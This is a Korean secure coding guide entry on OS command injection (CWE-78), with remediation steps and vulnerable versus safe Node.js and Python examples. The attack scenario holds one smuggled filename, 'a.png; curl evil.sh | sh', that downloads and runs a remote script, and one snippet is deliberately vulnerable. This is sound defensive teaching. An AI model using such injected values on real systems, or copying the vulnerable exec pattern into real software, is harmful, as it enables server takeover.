# 1-5 운영체제 명령어 삽입

## 무엇이 문제인가
요청 값을 셸 명령 문자열에 넣으면 `;`, `&&`, `$( )` 로 다른 명령이 함께 실행됩니다.

## 공격 시나리오
이미지 변환 기능이 `exec('convert ' + filename + ' out.png')` 로 구현되어 있으면, 파일명 `a.png; curl evil.sh | sh` 로 서버가 장악됩니다.

## 조치 방법
1. 가능하면 외부 명령 대신 라이브러리를 씁니다(이미지 처리: `sharp`).
2. 외부 명령이 필요하면 셸을 거치지 않는 `execFile`/`spawn` 에 **인자 배열**로 넘깁니다(`shell: true` 금지).
3. 인자는 허용 목록·형식 검사로 제한하고, 옵션으로 해석되지 않도록 `--` 뒤에 둡니다.

## 취약한 코드 → 안전한 코드
```ts
// 취약
exec(`convert ${file} -resize 50% out.png`);

// 안전: 셸 없이 인자 배열
import { execFile } from 'node:child_process';
if (!/^[\w.-]+\.(png|jpe?g)$/i.test(file)) throw new BadRequestException();
execFile('convert', ['--', file, '-resize', '50%', 'out.png']);

// 더 안전: 라이브러리 사용
await sharp(inputPath).resize({ width: 1024 }).toFile(outPath);
```
```python
# Python
subprocess.run(["convert", file, "out.png"], check=True)   # shell=False(기본)
```

## 조치 확인
재진단에서 같은 발견 ID 가 사라졌는지, 코드에 `shell: true` 가 남아 있지 않은지 확인합니다.

## 참고
- CWE-78: https://cwe.mitre.org/data/definitions/78.html
- 행정안전부·KISA 「소프트웨어 보안약점 진단가이드」(2021), KISA 「JavaScript 시큐어코딩 가이드」(2022)
